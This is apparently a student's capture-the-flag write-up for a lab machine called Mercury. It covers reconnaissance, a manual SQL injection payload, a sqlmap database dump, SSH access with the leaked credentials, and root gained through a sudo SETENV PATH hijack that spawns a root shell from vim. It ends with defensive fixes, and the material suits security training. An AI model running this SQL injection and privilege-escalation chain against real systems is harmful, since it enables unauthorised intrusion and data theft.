# Mercury — CTF Writeup

**Target:** 192.168.1.120
**Result:** Root and user flags obtained.

> **AI disclosure:** AI was used to help interpret the final privilege
> escalation step (a PATH-hijack / symlink technique) after consulting the
> class walkthrough, and to help organize this writeup from raw notes. All
> commands below were run and verified by me.

---

## Executive Summary

This engagement found a web application vulnerable to SQL injection, which
exposed a full database dump including user credentials. Those credentials
allowed SSH access, and a notes file on the server exposed a second,
base64-encoded password. That second account had a dangerously broad `sudo`
rule (`SETENV`) that, combined with a predictable `$PATH`, allowed full
escalation to root.

**Risk: High** — an unauthenticated SQL injection vulnerability led directly
to full system compromise.

---

## Recon

**Step 1 — Host discovery**

```bash
sudo arp-scan 192.168.1.0-192.168.1.250
```

![ARP scan result](mercury/ScreenShots/Arp-scan.png)

Identified the target at `192.168.1.120`.

**Step 2 — Port scan**

```bash
nmap -A 192.168.1.120
```

Result: two open services.

| Port | Service |
|------|---------|
| 22 | SSH |
| 8080 | HTTP |

**Step 3 — Web check**

```
http://192.168.1.120:8080
```

![Site under development](mercury/ScreenShots/http%3Aip-8080.png)

The root page returned a generic "site under development" message — not a
dead end, just a sign to look for other paths on the server rather than
assuming nothing was there.

**Step 4 — Directory discovery**

```bash
dirb http://192.168.1.120:8080/
```

![Dirb scan finding robots.txt](mercury/ScreenShots/dirb-command.png)

Found `/robots.txt`.

**Step 5 — Following the trail**

```
http://192.168.1.120:8080/robots.txt
```

![robots.txt contents](mercury/ScreenShots/http%3Aip-8080-robots.png)

`robots.txt` disallowed `/`, which — rather than hiding the site — pointed
back at it. Browsing to `/*` forced a Django error page that leaked the
real URL patterns the app handles:

```
http://192.168.1.120:8080/*
```

![Error page leaking the mercuryfacts path](mercury/ScreenShots/http%3Aip%3A8080-*.png)

That revealed `/mercuryfacts/`, which has a working page with a "Load a
fact" button that passes a `fact id` parameter — a classic injectable
pattern worth testing.

```
http://192.168.1.120:8080/mercuryfacts/
```

![mercuryfacts page](mercury/ScreenShots/http%3Aip-8080-mercuryfacts.png)

---

## Exploitation — SQL Injection

**Step 6 — Manual injection test**

Before automating with sqlmap, the `fact id` parameter was tested by hand
with a classic payload:

```
'or'1'='1'--
```

![Manual SQLi test on the parameter](mercury/ScreenShots/http%3A-ip-8080-%27or%271%27%3D%271%27--.png)

This confirmed the parameter was reacting to injected SQL syntax rather
than just being a dead end — enough signal to bring in sqlmap for a full
automated test.

**Step 7 — Automated SQLi testing**

```bash
sqlmap -u http://192.168.1.120:8080/mercuryfacts/ --dbs --batch
```

![sqlmap --dbs result, part 1](mercury/ScreenShots/sql-dbs-batch.png)
![sqlmap --dbs result, part 2](mercury/ScreenShots/sql-dbs-batch-part2.png)

Confirmed the `fact id` parameter was injectable (MySQL, time-based blind)
and enumerated available databases — `mercury` stood out.

```bash
sqlmap -u http://192.168.1.120:8080/mercuryfacts -D mercury --dumpall --batch
```

![sqlmap --dumpall result, part 1](mercury/ScreenShots/sql-dumpall-batch.png)
![sqlmap --dumpall result, part 2](mercury/ScreenShots/sql-dumpall-batch-part2.png)

Dumped the database's contents, which included a `users` table with a
`webmaster` account and password.

**Why `--batch`:** it accepts sqlmap's default answers automatically so the
scan runs unattended — standard for a non-interactive dump like this.

---

## Foothold

**Step 8 — SSH as webmaster**

```bash
ssh webmaster@192.168.1.120
```

![SSH login as webmaster](mercury/ScreenShots/ssh-webmaster.png)

```bash
cat user_flag.txt
```

![Reading user_flag.txt](mercury/ScreenShots/cat-user_flag-txt-webmaster.png)

```bash
cd mercury_proj/
ls
cat notes.txt
```

`notes.txt` contained a second account's credentials, base64-encoded:

```bash
echo "bWVyY3VyeW1lYW5kaWFtZXRlcmlzNDg4MGttCg==" | base64 -d
```

![Decoding the base64 password](mercury/ScreenShots/webmaster-echo-%22bwvy%22.png)

Decoded to the password for a `linuxmaster` account.

**Why this matters:** base64 is encoding, not encryption — storing a
password this way provides no real protection, only the illusion of it.

---

## Privilege Escalation — webmaster → linuxmaster → root

**Step 9 — Checking sudo rights**

```bash
su linuxmaster
sudo -l
```

![sudo -l showing SETENV on check_syslog.sh](mercury/ScreenShots/linuxmaster-sudo-l.png)

Result: `linuxmaster` can run `/usr/bin/check_syslog.sh` as root, with the
`SETENV` tag.

**Why `SETENV` matters:** normally `sudo` strips your environment variables
before running a command, specifically to prevent this kind of attack.
`SETENV` disables that protection — meaning anything `check_syslog.sh`
depends on from the environment (like `$PATH`) can be controlled by the
user running it, even though the script itself runs as root.

**Step 10 — Reading the script**

```bash
cat /usr/bin/check_syslog.sh
```

![Contents of check_syslog.sh](mercury/ScreenShots/linuxmaster-cat-usr-bin-check_syslog.png)

```bash
#!/bin/bash
tail -n 10 /var/log/syslog
```

The script calls `tail` without an absolute path — it trusts whatever
`tail` resolves to via `$PATH`.

**Step 11 — PATH hijack**

```bash
ln -s /usr/bin/vim tail
export PATH=$(pwd):$PATH
```

![Creating the fake tail symlink](mercury/ScreenShots/linuxmaster-ln-s-usr-bin-vim-tail.png)

```bash
sudo --preserve-env=PATH /usr/bin/check_syslog.sh
```

This creates a fake `tail` in the current directory that's actually `vim`,
then puts that directory first in `$PATH`. `--preserve-env=PATH` carries
that manipulated `$PATH` through to the root-run script — made possible by
`SETENV`. When the script tries to run `tail`, it runs the fake one (`vim`)
instead — as root.

```
:!/bin/bash
cd /root
cat root_flag.txt
```

![Root flag captured](mercury/ScreenShots/cat-root-flag.png)

Inside vim, `:!/bin/bash` runs a shell command without closing the editor.
Since vim itself is running as root at this point, the shell it spawns is
also root. Root flag captured.

---

## Key Lessons

| Mistake / gap | Correction |
|---|---|
| Didn't fully understand the PATH-hijack step at first | Looked it up, confirmed the mechanism (SETENV disabling env stripping, PATH resolution order) before writing it up — don't just copy a walkthrough command without understanding why it works |
| Treated the dead-looking webpage as a dead end initially | A "down for development" page doesn't mean no other paths exist — `robots.txt`, the `/*` error leak, and directory brute-forcing all found the real target |

## Fix / Defensive Recommendations

- **Input validation:** the `fact id` parameter needed parameterized queries
  or an ORM — string concatenation into SQL is what made this injectable.
- **Credential storage:** never store passwords with base64 "encoding" —
  use a proper password hash (bcrypt/argon2) and don't leave notes files
  with credentials on disk at all.
- **sudo rules:** avoid `SETENV` unless absolutely required. If a script
  needs elevated rights, call binaries by their absolute path (`/usr/bin/tail`)
  inside the script so `$PATH` manipulation can't substitute a different
  binary.

---

## Skill Check

Before the next writeup, answer this yourself:

> Why did putting `vim` in place of `tail` give a root shell, when just
> running `vim` normally as `linuxmaster` would not?

(Answer: the script was executed via `sudo --preserve-env=PATH`, so when it
ran what it thought was `tail`, that process — the fake `vim` — inherited
root privileges from the `sudo` context. The substitution trick only works
*because* the script runs as root; running the same fake binary yourself
without `sudo` would just open vim as your normal user.)
